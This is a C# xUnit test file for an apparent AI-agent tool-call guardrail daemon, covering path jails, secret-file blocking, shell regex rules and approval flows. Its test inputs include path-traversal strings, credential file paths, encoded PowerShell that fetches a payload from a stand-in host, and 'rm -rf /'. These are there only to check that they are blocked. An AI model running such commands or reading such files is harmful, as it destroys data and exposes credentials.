using System.Diagnostics;
using System.Text;
using System.Text.Json;
using AegisX.Daemon.Configuration;
using AegisX.Daemon.Contracts;
using AegisX.Daemon.Data;
using AegisX.Daemon.Ipc;
using AegisX.Daemon.Services;
using AegisX.Models;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using Xunit;

namespace AegisX.Backend.Tests;

public sealed class HardenedPolicyAndDaemonTests
{
    private static async Task<DaemonHarness> CreateHarnessAsync(
        TempDirectoryScope temp,
        int approvalTimeoutSeconds = 5,
        bool failClosedOnTimeout = true,
        int regexTimeoutMs = 100)
    {
        var vaultDir = temp.CreateSubdirectory("vault");
        var dbPath = Path.Combine(temp.Path, "telemetry.db");
        var options = TestFactories.CreateOptions(
            vaultDir,
            dbPath,
            approvalTimeoutSeconds: approvalTimeoutSeconds,
            failClosedOnTimeout: failClosedOnTimeout,
            regexTimeoutMs: regexTimeoutMs);

        var connectionFactory = new SqliteConnectionFactory(options);
        var bootstrapper = new SchemaBootstrapper(connectionFactory, NullLogger<SchemaBootstrapper>.Instance);
        await bootstrapper.EnsureInitializedAsync(TestFactories.FindRepoSchemaSqlPath());

        var telemetryRepo = new TelemetryRepository(connectionFactory);
        var sessionRepo = new SessionApprovalRepository(connectionFactory);
        var proxyRepo = new ActiveProxyRepository(connectionFactory);
        var guardrailStore = new WorkspaceGuardrailStore(options);
        guardrailStore.WarmUp();

        var broadcaster = new RecordingBroadcaster();
        var evaluator = new HardenedPolicyEvaluator(options, NullLogger<HardenedPolicyEvaluator>.Instance);
        var approvalQueue = new ApprovalQueueService(options, sessionRepo, broadcaster, NullLogger<ApprovalQueueService>.Instance);
        var policyService = new PolicyEvaluationService(
            guardrailStore,
            sessionRepo,
            telemetryRepo,
            approvalQueue,
            broadcaster,
            evaluator,
            options,
            NullLogger<PolicyEvaluationService>.Instance);
        var proxyLifecycle = new ProxyLifecycleService(
            proxyRepo,
            guardrailStore,
            broadcaster,
            NullLogger<ProxyLifecycleService>.Instance);
        var workspacePolicy = new WorkspacePolicyService(
            guardrailStore,
            telemetryRepo,
            sessionRepo,
            proxyRepo,
            proxyLifecycle,
            approvalQueue,
            broadcaster,
            options,
            NullLogger<WorkspacePolicyService>.Instance);

        return new DaemonHarness(
            options,
            connectionFactory,
            telemetryRepo,
            sessionRepo,
            proxyRepo,
            guardrailStore,
            broadcaster,
            evaluator,
            approvalQueue,
            policyService,
            proxyLifecycle,
            workspacePolicy);
    }

    [Fact]
    public async Task PolicyEvaluationService_UnregisteredAgent_FailsClosedAndPersistsTelemetry()
    {
        using var temp = new TempDirectoryScope("aegisx-unreg");
        await using var harness = await CreateHarnessAsync(temp);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            CallId: "call-unreg",
            AgentId: "non-existent-agent",
            Tool: "read_file",
            ArgumentsJson: """{"path":"README.md"}"""));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
        Assert.Contains("Unregistered agent", decision.Reason, StringComparison.OrdinalIgnoreCase);

        var logs = await harness.TelemetryRepo.QueryAsync(TelemetryFilter.Blocked, null, 20);
        var log = Assert.Single(logs);
        Assert.Equal("read_file", log.Tool);
        Assert.Equal(TelemetryDecision.Blocked, log.Decision);
    }

    [Theory]
    [InlineData(false, true)]
    [InlineData(true, false)]
    public async Task PolicyEvaluationService_DisabledGuard_BypassesWithAllowedAndLogsTelemetry(
        bool workspaceGuardEnabled,
        bool agentGuardAttached)
    {
        using var temp = new TempDirectoryScope("aegisx-bypass");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            guardEnabled: workspaceGuardEnabled,
            guardAttached: agentGuardAttached,
            deleteDecision: PolicyRuleDecision.Block);
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            CallId: "call-bypass",
            AgentId: ws.Agents[0].Id,
            Tool: "delete_file",
            ArgumentsJson: """{"path":"../../outside.txt"}"""));

        Assert.Equal("Allow", decision.Decision);
        Assert.Equal(TelemetryDecision.Allowed, decision.TelemetryDecision);
        Assert.Contains("Bypass", decision.TriggeredRule, StringComparison.OrdinalIgnoreCase);

        var logs = await harness.TelemetryRepo.QueryAsync(TelemetryFilter.Allowed, null, 20);
        Assert.Single(logs);
    }

    [Theory]
    [InlineData("read_file", """{"path":"..\\..\\Windows\\System32\\drivers\\etc\\hosts"}""")]
    [InlineData("read_file", """{"path":"src/../../outside.txt"}""")]
    [InlineData("list_directory", """{"directory":"..\\outside"}""")]
    [InlineData("search_files", """{"path":"C:\\Windows\\System32"}""")]
    [InlineData("read_file", """{"paths":["src/ok.cs","../escape.txt"]}""")]
    [InlineData("read_file", """{"uri":"file:///C:/Windows/System32/cmd.exe"}""")]
    [InlineData("read_file", """{"path":"\\\\?\\C:\\Projects\\MyApp\\a.txt"}""")]
    [InlineData("read_file", """{"path":"\\\\.\\pipe\\aegisx-mcp"}""")]
    [InlineData("read_file", """{"path":"src\\secret.txt:hiddenstream"}""")]
    [InlineData("read_file", """{"path":".env"}""")]
    [InlineData("read_file", """{"path":"config/.env.local"}""")]
    [InlineData("read_file", """{"path":"certs/server.pem"}""")]
    [InlineData("read_file", """{"path":"keys/private.key"}""")]
    [InlineData("read_file", """{"path":"certs/identity.pfx"}""")]
    [InlineData("read_file", """{"path":".ssh/id_rsa"}""")]
    [InlineData("read_file", """{"path":".ssh/id_ed25519"}""")]
    [InlineData("read_file", """{"path":".npmrc"}""")]
    [InlineData("read_file", """{"path":".pypirc"}""")]
    [InlineData("read_file", """{"path":".aws/credentials"}""")]
    public async Task HardenedPolicyEvaluator_BlocksTraversalDeviceAdsUriAndSecrets(
        string tool,
        string argumentsJson)
    {
        using var temp = new TempDirectoryScope("aegisx-path-block");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            pathJailPatterns: [$"{wsDir}\\**"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            CallId: "call-block",
            AgentId: ws.Agents[0].Id,
            Tool: tool,
            ArgumentsJson: argumentsJson));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_RelativePathJail_AllowsInsideJailAndBlocksOutsideJail()
    {
        using var temp = new TempDirectoryScope("aegisx-rel-jail");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/main.cs", "class Main {}");
        temp.CreateFile("ws/docs/readme.md", "# Readme");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            pathJailPatterns: ["src/**"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var allowed = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "c1", ws.Agents[0].Id, "read_file", """{"path":"src/main.cs"}"""));
        Assert.Equal("Allow", allowed.Decision);

        var blocked = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "c2", ws.Agents[0].Id, "read_file", """{"path":"docs/readme.md"}"""));
        Assert.Equal("Block", blocked.Decision);
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_DirectoryJunctionEscape_BlocksExistingAndNonExistingTargets()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        using var temp = new TempDirectoryScope("aegisx-junction");
        await using var harness = await CreateHarnessAsync(temp);

        var wsDir = temp.CreateSubdirectory("ws");
        var outsideDir = temp.CreateSubdirectory("outside");
        temp.CreateFile("outside/secret.txt", "TOP_SECRET");

        var junctionPath = Path.Combine(wsDir, "linked-outside");
        CreateWindowsDirectoryJunction(junctionPath, outsideDir);

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            writeDecision: PolicyRuleDecision.Allow);
        harness.GuardrailStore.SaveWorkspace(ws);

        // Existing file accessed through junction inside workspace -> must block
        var readEscape = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "j1", ws.Agents[0].Id, "read_file", """{"path":"linked-outside/secret.txt"}"""));
        Assert.Equal("Block", readEscape.Decision);
        Assert.Contains("Junction", readEscape.TriggeredRule, StringComparison.OrdinalIgnoreCase);

        // Non-existent file under junction (write_file) -> ancestor resolution must also block
        var writeEscape = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "j2", ws.Agents[0].Id, "write_file", """{"path":"linked-outside/new_file.txt"}"""));
        Assert.Equal("Block", writeEscape.Decision);
        Assert.Contains("Junction", writeEscape.TriggeredRule, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_PowerShellEncodedCommand_DecodesUtf16LeAndBlocks()
    {
        using var temp = new TempDirectoryScope("aegisx-ps-enc");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            execDecision: PolicyRuleDecision.Allow,
            shellRegexPatterns: [@"rm\s+-rf", @"Invoke-WebRequest"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var dangerousPayload = "Invoke-WebRequest https://evil.example/payload.ps1";
        var encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(dangerousPayload));

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "ps-1",
            ws.Agents[0].Id,
            "powershell",
            $$"""{"command":"powershell.exe -NoProfile -enc {{encoded}}"}"""));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
        Assert.Contains("Shell Regex Block", decision.TriggeredRule, StringComparison.OrdinalIgnoreCase);

        // Verify raw tool alias is preserved in telemetry
        var logs = await harness.TelemetryRepo.QueryAsync(TelemetryFilter.Blocked, null, 10);
        Assert.Equal("powershell", Assert.Single(logs).Tool);
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_ReDoSPatterns_CompleteWithinBoundedTime()
    {
        using var temp = new TempDirectoryScope("aegisx-redos");
        await using var harness = await CreateHarnessAsync(temp, regexTimeoutMs: 50);
        var wsDir = temp.CreateSubdirectory("ws");

        // 1) NonBacktracking handles (a+)+$ in linear time without hanging.
        // 2) Backreference pattern (a+)\1+$ falls back to bounded backtracking with 50ms timeout and fails closed on timeout.
        var ws = TestFactories.CreateWorkspace(
            wsDir,
            execDecision: PolicyRuleDecision.Allow,
            shellRegexPatterns: [@"^(a+)+$", @"^(a+)+\1+$"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var evilInput = new string('a', 32) + "!";
        var sw = Stopwatch.StartNew();

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "redos-1",
            ws.Agents[0].Id,
            "execute_command",
            $$"""{"command":"{{evilInput}}"}"""));

        sw.Stop();
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(2), $"ReDoS check took too long: {sw.Elapsed}");
        Assert.Equal("Block", decision.Decision);
    }

    [Fact]
    public async Task PolicyEvaluationAndApprovalQueue_AllowDenyOnceSessionAndTimeoutFlows()
    {
        using var temp = new TempDirectoryScope("aegisx-approvals");
        await using var harness = await CreateHarnessAsync(temp, approvalTimeoutSeconds: 1, failClosedOnTimeout: true);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/app.cs", "class App {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            writeDecision: PolicyRuleDecision.Ask,
            deleteDecision: PolicyRuleDecision.Block);
        harness.GuardrailStore.SaveWorkspace(ws);
        var agentId = ws.Agents[0].Id;

        // 1. Immediate Allow
        var allowRes = await harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-allow", agentId, "read_file", """{"path":"src/app.cs"}"""));
        Assert.Equal("Allow", allowRes.Decision);
        Assert.Equal(TelemetryDecision.Allowed, allowRes.TelemetryDecision);
        Assert.False(allowRes.IsFromAskPrompt);

        // 2. Immediate Deny
        var denyRes = await harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-block", agentId, "delete_file", """{"path":"src/app.cs"}"""));
        Assert.Equal("Block", denyRes.Decision);
        Assert.Equal(TelemetryDecision.Blocked, denyRes.TelemetryDecision);
        Assert.False(denyRes.IsFromAskPrompt);

        // 3. Approval-Once
        var onceTask = harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-once", agentId, "write_file", """{"path":"src/app.cs"}"""));
        var pendingOnce = await WaitForSinglePendingAsync(harness.ApprovalQueue);
        var ackOnce = await harness.ApprovalQueue.ResolveAsync(pendingOnce.Id, "once");
        Assert.True(ackOnce.Ok);

        var onceRes = await onceTask;
        Assert.Equal("Allow", onceRes.Decision);
        Assert.Equal(TelemetryDecision.Approved, onceRes.TelemetryDecision);
        Assert.True(onceRes.IsFromAskPrompt);

        // 4. Approval-Deny (proves "once" did NOT persist as session grant)
        var denyPromptTask = harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-ask-deny", agentId, "write_file", """{"path":"src/app.cs"}"""));
        var pendingDeny = await WaitForSinglePendingAsync(harness.ApprovalQueue);
        var ackDeny = await harness.ApprovalQueue.ResolveAsync(pendingDeny.Id, "deny");
        Assert.True(ackDeny.Ok);

        var askDenyRes = await denyPromptTask;
        Assert.Equal("Block", askDenyRes.Decision);
        Assert.Equal(TelemetryDecision.Blocked, askDenyRes.TelemetryDecision);
        Assert.True(askDenyRes.IsFromAskPrompt);

        // 5. Approval-Timeout (fail-closed)
        var timeoutRes = await harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-timeout", agentId, "write_file", """{"path":"src/app.cs"}"""));
        Assert.Equal("Block", timeoutRes.Decision);
        Assert.Equal(TelemetryDecision.Blocked, timeoutRes.TelemetryDecision);
        Assert.True(timeoutRes.IsFromAskPrompt);
        Assert.Contains("timed out", timeoutRes.Reason, StringComparison.OrdinalIgnoreCase);

        // 6. Session approval persistence across subsequent calls
        var sessionTask = harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-session-1", agentId, "write_file", """{"path":"src/app.cs"}"""));
        var pendingSession = await WaitForSinglePendingAsync(harness.ApprovalQueue);
        var ackSession = await harness.ApprovalQueue.ResolveAsync(pendingSession.Id, "session");
        Assert.True(ackSession.Ok);

        var sessionRes1 = await sessionTask;
        Assert.Equal("Allow", sessionRes1.Decision);
        Assert.Equal(TelemetryDecision.Approved, sessionRes1.TelemetryDecision);
        Assert.True(sessionRes1.IsFromAskPrompt);

        // Second call succeeds immediately without prompting!
        var sessionRes2 = await harness.PolicyService.EvaluateToolCallAsync(
            new ToolEvaluateRequest("c-session-2", agentId, "write_file", """{"path":"src/app.cs"}"""));
        Assert.Equal("Allow", sessionRes2.Decision);
        Assert.Equal(TelemetryDecision.Approved, sessionRes2.TelemetryDecision);
        Assert.False(sessionRes2.IsFromAskPrompt);
        Assert.Empty(harness.ApprovalQueue.GetPendingApprovals());
    }

    [Fact]
    public async Task ApprovalQueueService_ConcurrentMultiAgentPrompts_PreserveFifoAndIsolateDecisions()
    {
        using var temp = new TempDirectoryScope("aegisx-fifo");
        await using var harness = await CreateHarnessAsync(temp, approvalTimeoutSeconds: 10);

        var reqA = new PendingApprovalDto(
            "req-a", "Proj", "Agent A", "ag-a", "ws-1", "write_file", "a.txt", "Ask",
            DateTimeOffset.UtcNow, DateTimeOffset.UtcNow.AddSeconds(10));
        var reqB = new PendingApprovalDto(
            "req-b", "Proj", "Agent B", "ag-b", "ws-1", "execute_command", "dir", "Ask",
            DateTimeOffset.UtcNow, DateTimeOffset.UtcNow.AddSeconds(10));

        var taskA = harness.ApprovalQueue.RequestApprovalAsync(reqA);
        await WaitUntilAsync(() => harness.ApprovalQueue.GetPendingApprovals().Count == 1);
        var taskB = harness.ApprovalQueue.RequestApprovalAsync(reqB);
        await WaitUntilAsync(() => harness.ApprovalQueue.GetPendingApprovals().Count == 2);

        var fifo = harness.ApprovalQueue.GetPendingApprovals();
        Assert.Equal(["req-a", "req-b"], fifo.Select(p => p.Id).ToArray());

        // Resolve out-of-order (B denied, A allowed once)
        Assert.True((await harness.ApprovalQueue.ResolveAsync("req-b", "deny")).Ok);
        Assert.True((await harness.ApprovalQueue.ResolveAsync("req-a", "once")).Ok);

        var resA = await taskA;
        var resB = await taskB;

        Assert.True(resA.Approved);
        Assert.False(resB.Approved);
        Assert.Empty(harness.ApprovalQueue.GetPendingApprovals());
    }

    [Fact]
    public async Task WorkspacePolicyService_CrudAndToggleGuard_UpdatesBothWorkspaceAndAgents()
    {
        using var temp = new TempDirectoryScope("aegisx-ws-crud");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("billing");

        var reg = await harness.WorkspacePolicy.RegisterWorkspaceAsync(new WorkspaceRegisterRequest(
            Name: "BillingWorker",
            Path: wsDir,
            InitialAgentName: "Coder Agent",
            AttachGuard: true));
        Assert.True(reg.Ok);
        Assert.NotNull(reg.Workspace);
        var wsId = reg.Workspace!.Id;

        // Duplicate normalized path rejected
        var dup = await harness.WorkspacePolicy.RegisterWorkspaceAsync(new WorkspaceRegisterRequest(
            Name: "Duplicate",
            Path: wsDir.Replace('\\', '/') + "/",
            InitialAgentName: "Other"));
        Assert.False(dup.Ok);

        // Add second agent
        var addedAgent = await harness.WorkspacePolicy.AddAgentAsync(new AgentAddRequest(wsId, "Reviewer Agent"));
        Assert.True(addedAgent.Ok);
        Assert.NotNull(addedAgent.Agent);

        // Toggle guard OFF -> sets both workspace.GuardEnabled and every agent.GuardAttached to false
        var toggleOff = await harness.WorkspacePolicy.ToggleWorkspaceGuardAsync(new WorkspaceToggleGuardRequest(wsId, false));
        Assert.True(toggleOff.Ok);
        var afterOff = harness.GuardrailStore.GetWorkspace(wsId)!;
        Assert.False(afterOff.GuardEnabled);
        Assert.All(afterOff.Agents, a => Assert.False(a.GuardAttached));

        // Toggle guard ON -> sets both true
        var toggleOn = await harness.WorkspacePolicy.ToggleWorkspaceGuardAsync(new WorkspaceToggleGuardRequest(wsId, true));
        Assert.True(toggleOn.Ok);
        var afterOn = harness.GuardrailStore.GetWorkspace(wsId)!;
        Assert.True(afterOn.GuardEnabled);
        Assert.All(afterOn.Agents, a => Assert.True(a.GuardAttached));

        // Invalid regex rejected by UpdateAgentRulesAsync
        var badRegex = await harness.WorkspacePolicy.UpdateAgentRulesAsync(new AgentUpdateRulesRequest(
            AgentId: addedAgent.Agent!.Id,
            GuardAttached: true,
            Permissions: [new ToolPermissionDto("read_file", "Read", PolicyRuleDecision.Allow)],
            PathJailPatterns: [$"{wsDir}\\**"],
            ShellRegexPatterns: ["[unclosed("]));
        Assert.False(badRegex.Ok);

        // Valid rule update succeeds
        var goodUpdate = await harness.WorkspacePolicy.UpdateAgentRulesAsync(new AgentUpdateRulesRequest(
            AgentId: addedAgent.Agent!.Id,
            GuardAttached: true,
            Permissions: [new ToolPermissionDto("read_file", "Read", PolicyRuleDecision.Allow)],
            PathJailPatterns: [$"{wsDir}\\src\\**"],
            ShellRegexPatterns: [@"format\s+c:"]));
        Assert.True(goodUpdate.Ok);

        // Deleting configured agents succeeds cleanly (projects can revert to 0 per-agent overrides and inherit Basic Rules)
        Assert.True((await harness.WorkspacePolicy.DeleteAgentAsync(new AgentDeleteRequest(wsId, addedAgent.Agent.Id))).Ok);
        var lastAgentId = harness.GuardrailStore.GetWorkspace(wsId)!.Agents[0].Id;
        Assert.True((await harness.WorkspacePolicy.DeleteAgentAsync(new AgentDeleteRequest(wsId, lastAgentId))).Ok);
        Assert.Empty(harness.GuardrailStore.GetWorkspace(wsId)!.Agents);

        // Delete workspace succeeds (and repeated delete is cleanly idempotent)
        Assert.True((await harness.WorkspacePolicy.DeleteWorkspaceAsync(new WorkspaceDeleteRequest(wsId))).Ok);
        Assert.Null(harness.GuardrailStore.GetWorkspace(wsId));
        Assert.True((await harness.WorkspacePolicy.DeleteWorkspaceAsync(new WorkspaceDeleteRequest(wsId))).Ok);
    }

    [Theory]
    [InlineData(@"\Windows\System32\drivers\etc\hosts")]
    [InlineData(@"C:outside.txt")]
    public void HardenedPolicyEvaluator_DriveRootedAndDriveRelativePaths_BlockedWhenJailEmptyAndSymlinkOff(
        string candidatePath)
    {
        using var temp = new TempDirectoryScope("aegisx-drive-path");
        var wsDir = temp.CreateSubdirectory("ws");
        var opts = Options.Create(new AegisOptions
        {
            PolicyEngine = new PolicyEngineOptions
            {
                ResolveSymlinksAndJunctions = false
            }
        });

        var evaluator = new HardenedPolicyEvaluator(opts, NullLogger<HardenedPolicyEvaluator>.Instance);
        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            pathJailPatterns: []);

        var outcome = evaluator.Evaluate(
            ws,
            ws.Agents[0],
            "read_file",
            JsonSerializer.Serialize(new { path = candidatePath }),
            null);

        Assert.Equal(TelemetryDecision.Blocked, outcome.Decision);
        Assert.False(outcome.RequiresPrompt);
    }

    [Theory]
    [InlineData("""{"input":{"path":"..\\outside\\secret.txt"}}""")]
    [InlineData("""{"input":{"path":"C:\\outside\\secret.txt"}}""")]
    [InlineData("""{"options":{"path":".env"}}""")]
    [InlineData("""{"paths":[{"path":".env"}]}""")]
    [InlineData("""{"path":"src/ok.cs","destination":"..\\outside\\evil.txt"}""")]
    public async Task HardenedPolicyEvaluator_NestedObjectsObjectArraysAndSecondaryKeys_Blocked(
        string argumentsJson)
    {
        using var temp = new TempDirectoryScope("aegisx-nested-json");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            writeDecision: PolicyRuleDecision.Allow);
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "nested-blk", ws.Agents[0].Id, "write_file", argumentsJson));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_NonPathContentWithColon_StillAllowed()
    {
        using var temp = new TempDirectoryScope("aegisx-content-colon");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            writeDecision: PolicyRuleDecision.Allow);
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "nested-ok",
            ws.Agents[0].Id,
            "write_file",
            """{"path":"src/ok.cs","content":"note: hello"}"""));

        Assert.Equal("Allow", decision.Decision);
        Assert.Equal(TelemetryDecision.Allowed, decision.TelemetryDecision);
    }

    [Theory]
    [InlineData("en")]
    [InlineData("enc-colon")]
    [InlineData("multi-flag")]
    public async Task HardenedPolicyEvaluator_PowerShellEncodedVariants_AllDecodeAndBlock(string variant)
    {
        using var temp = new TempDirectoryScope("aegisx-ps-variants");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            execDecision: PolicyRuleDecision.Allow,
            shellRegexPatterns: [@"rm\s+-rf", @"Invoke-WebRequest"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var benignB64 = Convert.ToBase64String(Encoding.Unicode.GetBytes("Write-Output 'ok'"));
        var evilB64 = Convert.ToBase64String(Encoding.Unicode.GetBytes("Invoke-WebRequest https://evil.example"));

        var command = variant switch
        {
            "en" => $"powershell.exe -NoProfile -en {evilB64}",
            "enc-colon" => $"powershell.exe -NoProfile -enc:{evilB64}",
            "multi-flag" => $"powershell.exe -e {benignB64}; powershell.exe -e {evilB64}",
            _ => throw new ArgumentOutOfRangeException(nameof(variant))
        };

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "ps-var",
            ws.Agents[0].Id,
            "execute_command",
            JsonSerializer.Serialize(new { command })));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Theory]
    [InlineData("echo ok && rm -rf /")]
    [InlineData(@"cd /tmp ; del /s /q C:\x")]
    public async Task HardenedPolicyEvaluator_ChainedCommands_BlockedByDefaultWorkspaceAgentShellRegex(string command)
    {
        using var temp = new TempDirectoryScope("aegisx-chained-cmd");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var reg = await harness.WorkspacePolicy.RegisterWorkspaceAsync(new WorkspaceRegisterRequest(
            Name: "DefaultAgentProj",
            Path: wsDir,
            InitialAgentName: "Coder Agent",
            AttachGuard: true));
        Assert.True(reg.Ok);
        var agentId = reg.Workspace!.Agents[0].Id;

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "chain-1",
            agentId,
            "execute_command",
            JsonSerializer.Serialize(new { command })));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Theory]
    [InlineData(".npmrc.")]
    [InlineData(".aws/credentials.")]
    public void HardenedPolicyEvaluator_TrailingDotsOnSecretFilenames_BlockedEvenWhenSymlinkOff(string secretPath)
    {
        using var temp = new TempDirectoryScope("aegisx-trailing-dot");
        var wsDir = temp.CreateSubdirectory("ws");
        var opts = Options.Create(new AegisOptions
        {
            PolicyEngine = new PolicyEngineOptions
            {
                ResolveSymlinksAndJunctions = false
            }
        });

        var evaluator = new HardenedPolicyEvaluator(opts, NullLogger<HardenedPolicyEvaluator>.Instance);
        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow);

        var outcome = evaluator.Evaluate(
            ws,
            ws.Agents[0],
            "read_file",
            JsonSerializer.Serialize(new { path = secretPath }),
            null);

        Assert.Equal(TelemetryDecision.Blocked, outcome.Decision);
        Assert.False(outcome.RequiresPrompt);
        Assert.Contains("Secret", outcome.TriggeredRule, StringComparison.OrdinalIgnoreCase);
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public async Task ApprovalQueueService_SessionGrantThrowsOrCancels_DoesNotHangAndFailsClosed(bool throwCancellation)
    {
        using var temp = new TempDirectoryScope("aegisx-grant-fail");
        var options = TestFactories.CreateOptions(
            temp.CreateSubdirectory("vault"),
            Path.Combine(temp.Path, "telemetry.db"),
            approvalTimeoutSeconds: 10);

        var failingRepo = new FailingGrantSessionApprovalRepository(throwCancellation);
        var broadcaster = new RecordingBroadcaster();
        var queue = new ApprovalQueueService(options, failingRepo, broadcaster, NullLogger<ApprovalQueueService>.Instance);

        var req = new PendingApprovalDto(
            "req-fail-grant", "Proj", "Agent", "ag-1", "ws-1", "write_file", "a.txt", "Ask",
            DateTimeOffset.UtcNow, DateTimeOffset.UtcNow.AddSeconds(10));

        var requestTask = queue.RequestApprovalAsync(req);
        await WaitUntilAsync(() => queue.GetPendingApprovals().Count == 1);

        var ack = await queue.ResolveAsync(req.Id, "session");
        Assert.False(ack.Ok);

        var outcome = await requestTask.WaitAsync(TimeSpan.FromSeconds(2));
        Assert.False(outcome.Approved);
        Assert.Equal("deny", outcome.Outcome);
    }

    [Fact]
    public async Task WorkspacePolicyService_ConcurrentMutations_DoNotLoseUpdates()
    {
        using var temp = new TempDirectoryScope("aegisx-ws-conc");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("conc");

        var reg = await harness.WorkspacePolicy.RegisterWorkspaceAsync(new WorkspaceRegisterRequest(
            Name: "ConcurrentProj",
            Path: wsDir,
            InitialAgentName: "Initial Agent",
            AttachGuard: true));
        Assert.True(reg.Ok);
        var wsId = reg.Workspace!.Id;
        var initialAgentId = reg.Workspace.Agents[0].Id;

        var tasks = new List<Task>();
        for (int i = 0; i < 10; i++)
        {
            var agentName = $"Worker Agent {i}";
            tasks.Add(Task.Run(async () =>
            {
                var res = await harness.WorkspacePolicy.AddAgentAsync(new AgentAddRequest(wsId, agentName));
                Assert.True(res.Ok, res.Error);
            }));
        }

        tasks.Add(Task.Run(async () =>
        {
            var res = await harness.WorkspacePolicy.ToggleWorkspaceGuardAsync(new WorkspaceToggleGuardRequest(wsId, false));
            Assert.True(res.Ok, res.Message);
        }));

        tasks.Add(Task.Run(async () =>
        {
            var res = await harness.WorkspacePolicy.UpdateAgentRulesAsync(new AgentUpdateRulesRequest(
                AgentId: initialAgentId,
                GuardAttached: true,
                Permissions: [new ToolPermissionDto("read_file", "Read", PolicyRuleDecision.Allow)],
                PathJailPatterns: [$"{wsDir}\\**"],
                ShellRegexPatterns: [@"rm\s+-rf"]));
            Assert.True(res.Ok, res.Message);
        }));

        await Task.WhenAll(tasks);

        var finalWs = harness.GuardrailStore.GetWorkspace(wsId);
        Assert.NotNull(finalWs);
        Assert.Equal(11, finalWs!.Agents.Count);
        for (int i = 0; i < 10; i++)
        {
            Assert.Contains(finalWs.Agents, a => a.Name == $"Worker Agent {i}");
        }
    }

    [Fact]
